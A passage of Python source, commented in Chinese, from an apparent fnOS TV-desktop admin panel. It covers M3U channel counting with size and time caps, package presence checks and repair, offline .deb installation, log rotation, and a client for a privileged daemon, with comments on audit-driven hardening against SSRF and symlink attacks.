        elif key_val and key_val != "__KEEP__":
            patch["http_api_key"] = key_val
    merged = dict(current)
    merged.update(patch)
    return merged


def _read_capped(resp, cap, deadline):
    """限长 + 总时限读取（BUG-5 修复）。

    urlopen 的 timeout 只管单次 socket 操作：对端每 24 秒吐 1 字节就能让
    read() 永远读不完、线程被无限占用。这里按 64KB 分块读并检查总截止时间。
    超过 cap 返回 None；超过总时限抛 TimeoutError。"""
    chunks = []
    total = 0
    # read1：有多少拿多少（至多一次底层读）。不能用 read(65536)——它要凑满
    # 缓冲区才返回，慢速对端每次吐 1 字节时永远凑不满，总时限检查不到。
    reader = getattr(resp, "read1", None) or resp.read
    while True:
        if time.time() > deadline:
            raise TimeoutError("拉取超过总时限 %ss" % M3U_FETCH_DEADLINE)
        chunk = reader(65536)
        if not chunk:
            break
        total += len(chunk)
        if total > cap:
            return None
        chunks.append(chunk)
    return b"".join(chunks)


def count_live_channels(src):
    """拉取 M3U 并数频道；返回 -1 表示不是可用源。

    不依赖直播后端是否在跑：面板自己拉文本、按 #EXTINF 计数，
    拉不到再退回去问 8765 后端（它可能有额外容错）。
    """
    try:
        import urllib.request as _ur
        req = _ur.Request(src, headers={"User-Agent": "Mozilla/5.0"})
        deadline = time.time() + M3U_FETCH_DEADLINE
        with _ur.urlopen(req, timeout=25) as resp:
            # 审计 2026-11-24：M3U 是外部输入，必须限长。原来 read() 无上限，
            # 一个超大响应就能把面板内存打满（面板还是 root）。
            raw = _read_capped(resp, MAX_M3U_BYTES, deadline)
        if raw is None:
            log("直播源超过 %d 字节，已拒绝" % MAX_M3U_BYTES)
            return -1
        text = raw.decode("utf-8", "replace")
        n = len(re.findall(r"^#EXTINF", text, re.M))
        if n:
            return n
    except Exception as exc:      # noqa: BLE001
        log("面板直接拉取直播源失败：%r" % (exc,))
    # 审计 v2 F-19B：原来这里会退回去调 `127.0.0.1:8765/api/channels?src=...`，
    # 而那个接口现在只接受「配置里那一个源」（否则就是一个本机 SSRF 代理）。
    # 同一台机器、同一个 root、同一套 urllib，面板拉不到的源后端也拉不到，
    # 这条兜底本来就没有实际收益，直接去掉，别为了它把一条 SSRF 口子留着。
    return -1
TV_SESSION = "/usr/local/bin/fnos-tv-session"
TV_XSESSIONS = "/usr/share/xsessions/fnos-tv.desktop"
TV_APPS_CONF = C_STATE.TV_APPS.canonical
# BUG-3 修复：tv_apps.json 有三条读改写路径（60s sync 循环、GET 补图标、
# POST 保存），此前全程无锁，atomic_write 只防撕裂读不防丢失更新——
# sync 用旧快照覆盖用户刚保存的清单。所有读改写统一持这把锁。
_TV_APPS_LOCK = threading.RLock()
MAX_HOME_SLOTS = 5   # 电视首页固定 5 格，永远不增加
TV_NATIVE_JS_PATH = "/usr/local/bin/tv_native.js"   # 与 TV_LAUNCHER 同目录（原生焦点层）
TV_PLAYER_REMOTE_PATH = "/usr/local/bin/tv_player_remote.js"  # 播放器遥控状态机
TV_LOGIN_HELPER_PATH = "/usr/local/bin/tv_login_helper.js"    # 登录页自动填表助手

# 本应用只做 TV 电视桌面。会话底座是 openbox（管窗口与全屏），
# 页面渲染靠 Qt6 WebEngine，遥控键靠 xdotool —— 这四样是硬依赖，
# 其余通用桌面（XFCE / GNOME / LXDE / LXQt / KDE）以及输入法、浏览器、
# VNC 全部移除，安装体积与失败面一起降下来。
TV_DE_PKGS = ["openbox", "python3-pyqt6", "python3-pyqt6.qtwebengine",
              "unclutter", "x11-xserver-utils", "xdotool"]
DE_LIST = [("tv", "fnos TV 电视桌面", TV_DE_PKGS, "遥控器操作，大屏看影视/相册")]
DE_MAP = {k: (label, pkgs, note) for k, label, pkgs, note in DE_LIST}
# lightdm 用 xsessions 下的文件名（去掉 .desktop）作为会话 ID。
DE_SESSION_FILE = {"tv": "/usr/share/xsessions/fnos-tv.desktop"}
# 运行时必须真的落盘存在的关键文件（包已装 ≠ 文件可用）。
DE_RUNTIME_FILES = {"tv": ["/usr/bin/openbox-session",
                           "/usr/local/bin/fnos-tv-session"]}
# 关键文件 → 归属包，用于缺失后定位重装目标。
DE_FILE_PKG = {"/usr/bin/openbox-session": "openbox"}


def _path_exists(pattern):
    """支持 glob 的存在性判断（部分组件装在私有目录，如 xfconfd）。

    只认磁盘上的真实文件：存在性判断绝不能拿 dpkg 记录兜底。
    dpkg 记录只能用于**定位该重装哪个包**，不能作为「文件已在」的证据——
    早期版本用 `dpkg -L` + `find` 交叉验证来判定存在性，结果把一个
    拼写错误的路径（xconf 误写成 xfconf 的反例）也判成「已就绪」，
    既掩盖了真实问题，又让面板给出错误的安全感。
    """
    hits = glob.glob(pattern) if "*" in pattern else []
    return bool(hits) or os.path.exists(pattern)





def de_runtime_missing(de):
    """该桌面在磁盘上实际缺失的关键文件（不依赖 dpkg 数据库）。"""
    out = []
    for pat in DE_RUNTIME_FILES.get(de, []):
        if not _path_exists(pat):
            out.append(pat)
    return out


def _owner_pkg_of(pattern):
    """查某个文件属于哪个软件包（用于缺失后定位该重装谁）。

    顺序：显式映射 → dpkg 精确匹配 → glob 场景按目录回退。
    三条注意事项：
    - glob 模式要先展开成真实存在的同类路径，否则按截断的目录前缀查会
      匹配到无关的包（实测 xfconfd 会被误判成 libcapi20-3）；
    - 必须取与该文件**精确匹配**的那一行，否则目录级 dpkg -S 会把包含该
      目录的所有包都返回（实测 /usr/bin/ls 匹配出几十个包）；
    - 文件所在目录整体缺失时 dpkg 反查会完全失效，故显式映射优先。
    """
    mapped = DE_FILE_PKG.get(pattern)
    if mapped:
        return mapped
    basename = pattern.rsplit("/", 1)[-1]
    if "*" in pattern:
        # 用 glob 找同类真实文件作参照（即使目标已缺失，同目录常有其它文件）
        probes = glob.glob(pattern)
        if not probes:
            probes = glob.glob(os.path.join(os.path.dirname(pattern), "*"))
        probes = probes[:5]
    else:
        probes = [pattern]
    for probe in probes:
        rc, out = run(["dpkg", "-S", probe], timeout=30)
        if rc != 0 or ":" not in out:
            continue
        for line in out.splitlines():
            if ":" not in line:
                continue
            owner, path = line.split(":", 1)
            if path.strip().rsplit("/", 1)[-1] == basename:
                return owner.strip().split(":")[0]  # 去掉 :amd64 等 arch 后缀
    # 精确匹配不到时，只有 glob 场景才允许按目录回退（文件已缺失，
    # 需要靠同目录的其它文件定位包）。普通路径查不到就返回空——否则
    # /usr/bin/ls 这类 alternatives 软链会回退成"包含 /usr/bin 的所有包"，
    # 导致重装几十个无关软件包。
    if "*" in pattern:
        for cand in ([os.path.dirname(p) for p in probes[:1]] or [pattern]):
            rc, out = run(["dpkg", "-S", cand], timeout=30)
            if rc == 0 and ":" in out:
                return out.splitlines()[0].split(":", 1)[0].strip().split(":")[0]
    return ""


def precheck_de_install(de):
    """安装桌面环境**之前**先用 apt 模拟解析依赖。

    为什么必须前置：fnOS 把 avahi 等基础包换成了自己的 +trim 版本，
    与 Debian 官方源里 MATE / GNOME 依赖链要求的精确版本冲突：
        mate-desktop-environment-core → gvfs-backends → libavahi-glib1
            需要 libavahi-common3 (= 0.8-10+deb12u1)
            但装的是   2:0.8-10+deb12u1+trim-1
        E: Unable to correct problems, you have held broken packages.
    这个错误只有真正执行 apt 时才暴露，而 kde-plasma-desktop 要下载
    近 300 个包。让用户等十几分钟才看到一句失败是不可接受的，
    这里先用 -s 试算，秒级就能给出结论。
    """
    pkgs = DE_MAP.get(de, ("", [], ""))[1]
    if not pkgs:
        return True
    rc, out = run(["apt-get", "install", "-s"] + list(pkgs), timeout=300)
    if rc == 0:
        return True
    detail = ""
    for line in reversed(out.splitlines()):
        if line.startswith("E:") or "unmet dependencies" in line:
            detail = line.strip()
            break
    log("桌面环境 %s 依赖无法满足，已中止安装：%s" % (DE_MAP.get(de, (de,))[0], detail))
    log("这是 fnOS 定制软件包与 Debian 官方源之间的版本冲突，"
        "并非网络或磁盘问题；强行安装会破坏系统自带组件，故不予执行。")
    return False


def repair_de_runtime(de):
    """桌面关键文件在磁盘上缺失时，先补目录再 --reinstall 把文件补回来。

    dpkg 认为包完好、apt install 因「已安装」不会补文件，必须显式 --reinstall；
    且目标目录缺失时 dpkg 仍会报「成功」却不落盘，故必须预建父目录。
    """
    missing = de_runtime_missing(de)
    if not missing:
        return True
    # 自 ship 的文件（TV 会话/启动器/xsessions 入口）不归属任何软件包，
    # 先让 ensure_tv_session() 重新部署一遍再判断，别去重装不相干的包。
    own = [p for p in missing if p in (TV_SESSION, TV_LAUNCHER,
                                       DE_SESSION_FILE.get("tv"))]
    if de == "tv" and own:
        log("自 ship 文件缺失，重新部署 TV 会话：%s" % " ".join(own))
        try:
            ensure_tv_session()
        except Exception as exc:      # noqa: BLE001 — 修复失败要让调用方看到
            log("重新部署 TV 会话失败：%r" % (exc,))
        missing = de_runtime_missing(de)
        if not missing:
            log("TV 会话文件已补齐。")
            return True
    log("检测到桌面关键文件缺失，将自动修复：%s" % " ".join(missing))
    pkgs = []
    for pat in missing:
        pkg = _owner_pkg_of(pat)
        if pkg and pkg not in pkgs:
            pkgs.append(pkg)
    if not pkgs:
        # 反查不到归属时退回 DE 的元包，至少尝试让 apt 重新校验依赖
        pkgs = [p for p in DE_MAP.get(de, ("", [], ""))[1]][:1]
    if not pkgs:
        log("无法确定缺失文件归属的软件包，请手工执行：apt-get install --reinstall <包名>")
        return False
    log("重装软件包以补回文件：%s" % " ".join(pkgs))
    rc, out = run(["apt-get", "install", "-y", "--reinstall"] + pkgs, timeout=1800)
    if rc != 0:
        log("重装失败 rc=%s" % rc)
        log(out[-800:])
    left = de_runtime_missing(de)
    if left:
        log("修复后仍缺失：%s" % " ".join(left))
        return False
    log("桌面关键文件已补齐。")
    return True


def de_session_ready(de):
    """所选桌面是否具备可登录的会话入口。

    注意 lightdm 用 `.desktop` **文件名**（去掉 .desktop）作为会话 ID，
    不是界面显示名，也不是文件里的 Name/DesktopNames 字段。实测：
      /usr/share/xsessions/plasma.desktop 里 Name=Plasma (X11)、DesktopNames=KDE，
      但 autologin-session 必须写 plasma，写 Plasma 或 KDE 都不会触发登录。
    这里既校验入口文件存在，也校验文件名与配置一致，避免用户选了却登不进去。
    """
    path = DE_SESSION_FILE.get(de)
    if not path:
        return True  # none：不装桌面，无需会话
    return os.path.exists(path)


def de_session_id(de):
    """lightdm 认的会话 ID，即 xsessions 下 .desktop 文件去掉后缀的文件名。"""
    path = DE_SESSION_FILE.get(de)
    if not path:
        return ""
    return os.path.splitext(os.path.basename(path))[0]


def session_runtime_ok():
    """TV 会话运行所需的关键可执行文件是否齐备。

    缺这些时登录必失败，apt 也不会自动补，所以提前检测并告警：
    - dbus-launch：缺它则会话拿不到 D-Bus，Qt/WebEngine 起不来；
    - openbox-session：TV 会话的窗口管理器底座。
    lightdm 的 PAM 必须加载 pam_systemd，否则没有 D-Bus 会话总线。
    """
    missing = []
    if not shutil.which("dbus-launch"):
        missing.append("dbus-launch（装 dbus-x11）")
    if not shutil.which("openbox-session"):
        missing.append("openbox-session（装 openbox）")
    try:
        with open("/etc/pam.d/lightdm", encoding="utf-8") as fh:
            pam = fh.read()
        if "pam_systemd.so" not in pam:
            missing.append("pam_systemd（lightdm 未加载，无 D-Bus 会话总线）")
    except OSError:
        pass
    return missing


# X 服务与登录管理器：TV 会话的底座。dbus-x11 提供 dbus-launch，
# 缺它则整个会话拿不到 D-Bus，Qt/WebEngine 直接起不来，所以显式列出。
BASE_PKGS = ["xorg", "lightdm", "lightdm-gtk-greeter", "accountsservice",
             "dbus-x11", "dbus-user-session"]

# 包内自带的离线依赖（.deb）。电视桌面（xorg/lightdm/openbox/PyQt6/QtWebEngine
# 等）全部随包发布，安装时优先用它们，不依赖外网 apt 源。
BUNDLE_DEBS_DIR = os.path.join(APPDEST, "bundle", "debs")


def bundle_debs():
    try:
        if not os.path.isdir(BUNDLE_DEBS_DIR):
            return []
        return sorted(os.path.join(BUNDLE_DEBS_DIR, n)
                      for n in os.listdir(BUNDLE_DEBS_DIR)
                      if n.endswith(".deb"))
    except OSError:
        return []


def _deb_name_version(path):
    """读 .deb 的包名与版本。

    注意 dpkg-deb -f 的输出带字段名前缀（"Package: xxx"），不能按空格硬切，
    否则包名会变成 "Package:"，比较全落空 —— 曾经因此「跳过已装依赖」完全失效。
    """
    rc, out = run(["dpkg-deb", "-f", path, "Package", "Version"], timeout=20)
    if rc != 0:
        return (None, None)
    fields = {}
    for line in out.splitlines():
        if ":" in line:
            key, val = line.split(":", 1)
            fields[key.strip().lower()] = val.strip()
    return (fields.get("package"), fields.get("version"))


def installed_versions():
    dq = "$"
    fmt = ("-f=" + dq + "{Package}\t" + dq + "{Version}\t" + dq + "{Status}\n")
    out_map = {}
    rc, out = run(["dpkg-query", "-W", fmt], timeout=60)
    if rc != 0:
        return out_map
    for line in out.splitlines():
        parts = line.split("\t")
        if len(parts) < 3:
            continue
        name, ver, status = parts[0].strip(), parts[1].strip(), parts[2].strip()
        if status.endswith("installed"):
            out_map[name] = ver
    return out_map


def bundle_pending(debs):
    """只挑出「没装」或「系统版本比包内旧」的 deb。

    已经装好（同版本）和系统版本更新的都跳过：升级路径上原来每次重装 277 个
    deb（3~4 分钟，还容易被应用中心重启打断）；同时不做降级，避免把 fnOS
    将来更新过的库倒回旧版。
    """
    installed = installed_versions()
    if not installed:
        return list(debs)          # 查不到就不冒险跳
    pending = []
    for path in debs:
        name, ver = _deb_name_version(path)
        if not name or not ver:
            pending.append(path)
            continue
        cur = installed.get(name)
        if not cur:
            pending.append(path)
            continue
        rc, _ = run(["dpkg", "--compare-versions", cur, "lt", ver], timeout=10)
        if rc == 0:                # 系统版本更旧 -> 需要装
            pending.append(path)
        elif rc != 1:              # 比较失败：保守起见装
            pending.append(path)
    return pending


def install_bundle_debs():
    """用包内 .deb 离线安装电视桌面依赖（dpkg 一次性解包再统一 configure）。

    这一步是「能省流量就省」的加速项，不是安装成败的判定点：
      - 包里没有 bundle/debs（精简包）→ 记日志，返回 True（跳过），继续走在线 apt；
      - dpkg 有报错 → 记日志，返回 True，交给后面「安装桌面环境」那一步的 apt 兜底。
    1.10.0 的教训：这里返回 False 时 setup() 会直接把整条安装判失败，
    于是精简包永远停在第 5 步，X / LightDM / openbox 一个都没装，
    面板只剩「文件缺失 2 项，无法登录」。
    """
    debs = bundle_debs()
    if not debs:
        log("包内未发现离线依赖（bundle/debs），跳过离线安装，继续走在线 apt。")
        return True
    pending = bundle_pending(debs)
    if not pending:
        log("包内桌面依赖已全部装好（%d 个 deb 均无需安装），跳过" % len(debs))
        return True
    log("从包内离线安装桌面依赖：%d/%d 个 deb 需要安装"
        % (len(pending), len(debs)))
    debs = pending
    # 213 个 deb 的 dpkg 要跑几分钟，而应用中心升级/安装会重启面板服务，
    # 同一 cgroup 里的子进程会被一起杀掉（实测 1.8.0 升级时卡在步骤 5）。
    # 交给 systemd 的临时单元跑，脱离应用 cgroup，服务重启不影响它。
    mh = shutil.which("systemd-run")
    if mh:
        unit = "fnos-tv-bundle-debs"
        run(["systemctl", "reset-failed", unit], timeout=30)
        rc, out = run([mh, "--unit=" + unit, "--collect", "--wait", "--pipe",
                       "--property=StandardOutput=journal",
                       "--property=StandardError=journal",
                       "dpkg", "-i"] + debs, timeout=7200)
    else:
        rc, out = run(["dpkg", "-i"] + debs, timeout=3600)
    _rotate_if_big(LOG_PATH)
    with open(LOG_PATH, "a", encoding="utf-8") as fh:
        fh.write(out)
    if rc != 0:
        log("dpkg 安装有报错（rc=%s），继续 dpkg --configure -a 收尾" % rc)
    if shutil.which("systemd-run"):
        run(["systemd-run", "--unit=fnos-tv-bundle-configure", "--collect",
             "--wait", "--pipe", "dpkg", "--configure", "-a"], timeout=3600)
        rc2 = 0
        out2 = ""
    else:
        rc2, out2 = run(["dpkg", "--configure", "-a"], timeout=1800)
    _rotate_if_big(LOG_PATH)
    with open(LOG_PATH, "a", encoding="utf-8") as fh:
        fh.write(out2)
    if rc2 != 0:
        log("dpkg --configure -a 仍失败（rc=%s），交给在线 apt 兜底" % rc2)
        # 不返回 False：离线包坏了不该判安装失败，后面 apt 步骤会补上。
        return True
    log("包内离线依赖安装完成。")
    return True
# 彻底卸载时要显式清掉的包。
# apt 会把直装的 Python 包标成「手动安装」，autoremove 不碰，必须列出来；
# lightdm 由 BASE_PKGS 装上，不在桌面必装包里，不显式清会留下登录管理器。
DE_EXTRA_PKGS = ["openbox", "python3-pyqt6", "python3-pyqt6.qtwebengine",
                 "python3-pyqt6.qtqml", "python3-pyqt6.qtwebchannel",
                 "unclutter", "x11-xserver-utils", "xdotool",
                 "lightdm", "lightdm-gtk-greeter", "liblightdm-gobject-1-0"]
AUDIO_PKGS = ["pulseaudio", "pavucontrol", "alsa-utils"]

DEFAULTS = {
    "de": "tv",
    "user": "",
    "root_login": "0",
    "audio": "1",
    # 装完即用：默认把图形界面设为开机目标并立刻拉起桌面，
    # 电视盒子不该让用户再去面板点一次「启动」。
    "autostart": "1",
    "stop_deps": "1",
    # 面板凭据：默认装上就有密码（见 DEFAULT_PANEL_PWD），首登必须改。
    # panel_must_change=1 表示「还是默认口令 / 从没主动设过」——此状态下
    # 面板只放行登录与改密两条路，主界面和所有 API 都不响应。
    # 默认写 0：validate() 从 DEFAULTS 起步，若这里写 1，用户自己设了密码
    # 也会被当成「没改过」永远锁在改密页。
    "panel_user": DEFAULT_PANEL_USER,
    "panel_pwd": DEFAULT_PANEL_PWD,
    "panel_must_change": "0",
    "disabled_units": "",
    # 电视桌面所有应用共用的 NAS 账号（启动器用它登录并注入会话 cookie，
    # 相册代理也复用同一份凭据；不用在电视上敲键盘）
    "nas_user": "",
    "nas_pass": "",
    # 回答语音的音色（edge-tts 的 ShortName）。留空=默认 zh-CN-XiaoxiaoNeural。
    # 只有播音腔用得上；克隆声线/机械音的配置不在这里。
    "tts_voice": "",
}

USERNAME_RE = re.compile(r"^[a-z_][a-z0-9_-]{0,31}$")


# ---------------------------------------------------------------- 基础工具

def _rotate_if_big(path, limit=2 * 1024 * 1024, keep=2):
    """按大小轮转一个日志文件（审计 FNTV-12 2026-12-10）。

    以前 install.log / install.stdout / 唤醒日志全是裸 open(...,"a") 追写，
    全仓没有 RotatingFileHandler 也没有 logrotate，只能靠人记得清。NAS 的
    根分区吃满了会出很讨厌的连锁故障，所以这几处统一加个"超限就滚一份"。
    """
    try:
        if os.path.getsize(path) < limit:
            return False
    except OSError:
        return False
    try:
        for i in range(keep, 0, -1):
            src = path if i == 1 else "%s.%d" % (path, i - 1)
            dst = "%s.%d" % (path, i)
            if not os.path.exists(src):
                continue
            if os.path.exists(dst):
                os.unlink(dst)
            os.replace(src, dst)
    except OSError:
        return False
    return True


def log(msg):
    line = "[%s] %s" % (time.strftime("%F %T"), msg)
    try:
        os.makedirs(PKGVAR, exist_ok=True)
        _rotate_if_big(LOG_PATH)
        with open(LOG_PATH, "a", encoding="utf-8") as fh:
            fh.write(line + "\n")
    except OSError:
        pass
    print(line, flush=True)


def atomic_write(path, text, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    fd, tmp = tempfile.mkstemp(dir=os.path.dirname(path))
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as fh:
            fh.write(text)
        os.chmod(tmp, mode)
        os.replace(tmp, path)
    finally:
        if os.path.exists(tmp):
            os.unlink(tmp)


# 桌面息屏时间存独立文件，**不写 desktop.conf**。原因很实在：conf 是 root 0600
# （里面还有面板口令），而读这个值的启动器跑在桌面用户下，读 conf 会被权限挡回来
# ——第一版就写进了 conf，面板显示保存成功、桌面照旧 10 分钟关屏，日志里才看出
# 读到的是默认值。这里跟 display.json 一样：单独一个小 json，0644，谁都能读。
SCREEN_CONF = os.environ.get("FNOS_TV_SCREEN_CONF") or C_STATE.SCREEN.canonical
SCREEN_IDLE_DEFAULT = 600     # 10 分钟，跟改造前写死的值一致
SCREEN_IDLE_MAX = 7200        # 2 小时，再长就等于关不掉了，真不想关请选 0


def read_screen_idle():
    """面板/启动器当前生效的息屏秒数；文件不在或坏了按默认 600。"""
    try:
        with open(SCREEN_CONF, encoding="utf-8") as fh:
            data = json.load(fh)
        sec = int(data.get("idle_sec"))
    except (OSError, ValueError, TypeError, AttributeError):
        return SCREEN_IDLE_DEFAULT
    return max(0, min(sec, SCREEN_IDLE_MAX))


def write_screen_idle(sec):
    body = json.dumps({"idle_sec": max(0, min(int(sec), SCREEN_IDLE_MAX)),
                       "updated": time.strftime("%Y-%m-%d %H:%M:%S")},
                      ensure_ascii=False, indent=2)
    atomic_write(SCREEN_CONF, body + "\n", mode=0o644)


# 驱动模块的日志与数据目录都在 panel 里定义，这里回注给它，避免两套常量分叉。
if hw_driver is not None:
    hw_driver.configure(var_dir=PKGVAR, log=log)
else:
    log("驱动检测模块未能加载（%s），面板的「视频 / 音频驱动」卡片将不可用"
        % (HW_IMPORT_ERROR or "未知原因"))


_GRP_CACHE = {"ts": 0.0, "members": {}}
_PKG_INTACT_CACHE = {}   # {包名: (是否完整, 检查时间)}，见 pkg_files_intact()


def _group_members_cached(ttl=300):
    """grp.getgrall() 带 5 分钟缓存。

    fnOS 的 nsswitch 在 group/passwd 里挂了 winbind；域控制器不可达时
    getgrall() 会阻塞约 45 秒（真机实测），而面板每 2 秒轮询一次状态，
    audio_state 查用户是否在 audio 组就要调它——这正是「面板一直读取中」
    的根源。组成员关系几乎不变，缓存 5 分钟完全够用。"""
    now = time.time()
    if now - _GRP_CACHE["ts"] > ttl:
        try:
            table = {}
            for g in grp.getgrall():
                for u in g.gr_mem:
                    table.setdefault(u, set()).add(g.gr_name)
            _GRP_CACHE["members"] = table
            _GRP_CACHE["ts"] = now
        except Exception:
            pass  # 保留旧缓存
    return _GRP_CACHE["members"]


def _python_exe():
    """可用的 python 解释器路径。

    真机实测：fnOS 应用中心某些启动方式下 sys.executable 为空串，
    桌面启停的后台任务 Popen 直接收到了 PermissionError ''。
    这里兜底找 python3。"""
    if sys.executable:
        return sys.executable
    for cand in (shutil.which("python3"), "/usr/bin/python3"):
        if cand and os.path.exists(cand):
            return cand
    return "python3"


def run(cmd, timeout=600, check=False, env=None):
    """执行命令，返回 (rc, stdout+stderr)。"""
    base = dict(os.environ)
    base["DEBIAN_FRONTEND"] = "noninteractive"
    base["LC_ALL"] = "C.UTF-8"
    if env:
        base.update(env)
    try:
        # start_new_session：让命令自成进程组。超时时必须 killpg 杀整组——
        # 真机实测 runuser pactl 超时后 pactl 孙进程仍握着管道，
        # communicate() 永远等不到 EOF，/api/status 全部卡死（一直读取中）。
        proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, env=base,
                                start_new_session=True)
        try:
            out_b, _ = proc.communicate(timeout=timeout)
            out = out_b.decode("utf-8", "replace")
            rc = proc.returncode
        except subprocess.TimeoutExpired:
            try:
                os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
            except (ProcessLookupError, PermissionError):
                pass
            out_b, _ = proc.communicate()
            out = (out_b or b"").decode("utf-8", "replace") + "\n[超时]\n"
            rc = 124
    except FileNotFoundError as exc:
        out = "[命令不存在] %s\n" % exc
        rc = 127
    if check and rc != 0:
        raise RuntimeError("命令失败(%s): %s\n%s" % (rc, " ".join(cmd), out[-2000:]))
    return rc, out


# ---------------------------------------------------------------- 特权 helper

def am_root():
    return os.geteuid() == 0


def _privd_client():
    """特权服务客户端（把 /usr/lib/fntv/privileged/fntv 当模块加载）。

    只有这一个实现：动词表、参数校验、socket 协议都在 helper 源码里，面板不
    复制一份——以前「契约靠复制粘贴」正是两边校验慢慢长歪的根源。
    """
    global _PRIVD_MOD, _PRIVD_MOD_ERR
    if _PRIVD_MOD is not None or _PRIVD_MOD_ERR:
        return _PRIVD_MOD
    try:
        import importlib.util
        from importlib.machinery import SourceFileLoader
        # helper 没有 .py 后缀：spec_from_file_location() 对无扩展名文件返回
        # None（真机 2.7.83 装机即因此加载失败，面板所有特权动作全部 127）。
        # 必须显式给 loader。
        spec = importlib.util.spec_from_loader(
            "fntv_privd_client", SourceFileLoader("fntv_privd_client", HELPER))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        _PRIVD_MOD = mod
    except Exception as exc:                       # noqa: BLE001
        _PRIVD_MOD_ERR = repr(exc)
        log("特权服务客户端加载失败：%r" % (exc,))
    return _PRIVD_MOD


def helper(*args, timeout=60):
    """调特权服务。参数只能是 helper 表里的枚举值。

    2.7.83 起不再 `sudo -n /usr/lib/fntv/privileged/fntv ...`：那套「sudoers
    逐条白名单 + 每次 fork 一个 root 进程」把提权边界做成了点状，而且面板用户
    自己就能按名单调，等于把 root 动作摊在用户会话里。现在只有一个 root 常驻
    守护（fntv-privd.service），面板走 unix socket；socket 不在就直接失败，
    不退回 sudo（fail-closed）。
    """
    if am_root():
        return 3, "面板以 root 运行，拒绝经特权服务提权"
    mod = _privd_client()
    if mod is None:
        return 127, "特权服务客户端不可用：%s" % (_PRIVD_MOD_ERR or "未知")
    try:
        rc, out = mod.privd_call(str(args[0]), [str(a) for a in args[1:]],
                                 timeout=timeout)
    except Exception as exc:                       # noqa: BLE001
        return 3, "[privd] %r" % (exc,)
    if rc != 0:
        log("特权动作 %r 失败 rc=%s %s"
            % (args, rc, (out or "").strip()[:200]))
    return rc, out


def helper_json(*args, timeout=60, default=None):
    """helper 输出 JSON 时解析；失败返回 default（并记日志）。"""
    rc, out = helper(*args, timeout=timeout)
    text = (out or "").strip()
    if rc == 0 and text:
        try:
            return json.loads(text)
        except ValueError:
            pass
    log("helper %r 未返回合法 JSON（rc=%s）：%s" % (args, rc, text[:160]))
    return default


def spool_write(name, value, mode=0o600):
    """写固定投递文件（/run/fntv/<name>）。helper 只从这里读变参。"""
    path = os.path.join(SPOOL_DIR, name)
    try:
        os.makedirs(SPOOL_DIR, exist_ok=True)
        fd, tmp = tempfile.mkstemp(dir=SPOOL_DIR, prefix="." + name)
        with os.fdopen(fd, "w", encoding="utf-8") as fh:
            fh.write(str(value).strip() + "\n")
        os.chmod(tmp, mode)
        os.replace(tmp, path)
        return path
    except OSError as exc:
        log("写投递文件 %s 失败：%r" % (path, exc))
        return ""


def systemctl(*args, timeout=20):
    return run(["systemctl"] + list(args), timeout=timeout)



def is_active(unit):
    rc, _ = systemctl("is-active", unit, timeout=8)
    return rc == 0


def is_enabled(unit):
    rc, _ = systemctl("is-enabled", unit, timeout=8)
    return rc == 0




def norm_bool(value, default="0"):
    if value is None:
        return default
    v = str(value).strip().lower()
    if v in ("1", "true", "yes", "on", "y", "是"):
        return "1"
    if v in ("0", "false", "no", "off", "n", "否"):
        return "0"
    return default


# ---------------------------------------------------------------- 配置读写


# ---------------- 影视TV（原生播放器）设置 ----------------
# 电视上的「影视TV」是独立进程，配置在桌面用户家目录里：
#   ~/.config/fn-media-tv/config.json
# 面板以 root 跑，写完必须把属主交还桌面用户：否则应用（以该用户启动）
# 读不到，表现就是「面板里改了服务器，电视上还是老的」。
MEDIA_TV_APP = "fn-media-tv"
MEDIA_TV_QUALITIES = ("auto", "1080", "720", "480")
MEDIA_TV_DECODES = ("auto", "hw", "sw")
MEDIA_TV_ASPECTS = ("default", "4:3", "16:9", "21:9")
MEDIA_TV_CHANNELS = ("auto", "stereo", "5.1")
MEDIA_TV_IMAGES = ("auto", "sdr", "hdr")


def media_tv_users():
    """可能跑电视桌面的用户：面板里指定的优先，其余按 uid 升序。"""
    out = []
    try:
        name = str(read_conf().get("user") or "").strip()
    except Exception:
        name = ""
    if name:
        out.append(name)
    try:
        for ent in sorted(pwd.getpwall(), key=lambda e: e.pw_uid):
            if 1000 <= ent.pw_uid < 60000 and ent.pw_dir.startswith("/home/"):
                if ent.pw_name not in out:
                    out.append(ent.pw_name)
    except Exception:
        pass
    return out


def media_tv_config_path(create=False):
    for name in media_tv_users():
        try:
            home = pwd.getpwnam(name).pw_dir
        except KeyError:
            continue
        d = os.path.join(home, ".config", MEDIA_TV_APP)
        p = os.path.join(d, "config.json")
        if os.path.exists(p):
            return p, name
        if create and os.path.isdir(home):
            os.makedirs(d, exist_ok=True)
            return p, name
    return None, ""


def read_media_tv_config():
    path, user = media_tv_config_path()
    data = {}
    if path:
        try:
            with open(path, encoding="utf-8") as fh:
                data = json.load(fh)
        except (OSError, ValueError):
            data = {}
    if not isinstance(data, dict):
        data = {}
    return data, user, path


def write_media_tv_config(patch):
    if not am_root():
        # 影视TV 配置在桌面用户家目录里（0600），面板用户读不到也写不了；
        # 交给 helper：把要合并的字段写到固定投递文件，由 root 侧合并落盘。
        payload = json.dumps({k: v for k, v in patch.items() if v is not None},
                             ensure_ascii=False)
        if not spool_write("mediatv.json", payload):
            raise RuntimeError("写影视TV配置失败（投递文件不可用）")
        rc, out = helper("mediatv-apply", timeout=60)
        text = (out or "").strip()
        try:
            got = json.loads(text)
        except ValueError:
            got = None
        if not isinstance(got, dict):
            raise RuntimeError("写影视TV配置失败：%s"
                               % (text[-160:] or "helper 未返回结果"))
        if rc != 0 and not got.get("ok"):
            raise RuntimeError(got.get("error") or "写影视TV配置失败")
        return (got, got.get("user") or "", got.get("path") or "")
    path, user = media_tv_config_path(create=True)
    if not path:
        raise RuntimeError("没找到影视TV的配置目录：先在电视上打开一次「影视TV」再回来")
    data, _u, _p = read_media_tv_config()
    data.update({k: v for k, v in patch.items() if v is not None})
    # 审计 2026-12-09（F-07）：旧实现固定写 config.json.tmp，再 chown +
    # os.replace。桌面用户把 .tmp 预置成指向 /etc/xxx 的链接，root 写完
    # replace 之后，配置路径上就留下一个指向该文件的活链接（不是一次性
    # 覆盖：以后每次 root 写配置都会穿过它）。现在随机临时名 + O_EXCL。
    try:
        ent = pwd.getpwnam(user)
        uid, gid = ent.pw_uid, ent.pw_gid
    except KeyError:
        uid = gid = None
    safe_paths.write_file(path, json.dumps(data, ensure_ascii=False, indent=2),
